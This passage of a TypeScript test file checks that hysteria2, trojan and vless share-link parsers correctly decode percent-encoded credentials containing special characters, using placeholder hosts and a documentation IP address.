    vless: (link: string) => (parseVlessLink(link)?.settings as { id?: unknown })?.id,
  };
  it.each([
    ['a@b', 'a%40b', 'a%40b'],
    ['p/w', 'p%2Fw', 'p%2Fw'],
    ['h#1', 'h%231', 'h%231'],
    ['u:p', 'u%3Ap', 'u%3Ap'],
    ['a b', 'a%20b', 'a%20b'],
    ['p@ss/w+rd=', 'p%40ss%2Fw%2Brd%3D', 'p%40ss%2Fw+rd%3D'],
  ])('reads %j back from each link', (want, queryEscaped, vlessEscaped) => {
    const at = '@203.0.113.9:8443?';
    expect(
      credential.hysteria2(
        `hysteria2://${queryEscaped}${at}alpn=h3&fp=chrome&security=tls&sni=example.test#n-user`,
      ),
    ).toBe(want);
    expect(credential.trojan(`trojan://${queryEscaped}${at}security=none&type=tcp#n-user`)).toBe(
      want,
    );
    expect(
      credential.vless(`vless://${vlessEscaped}${at}encryption=none&security=none&type=tcp#n-user`),
    ).toBe(want);
  });
});
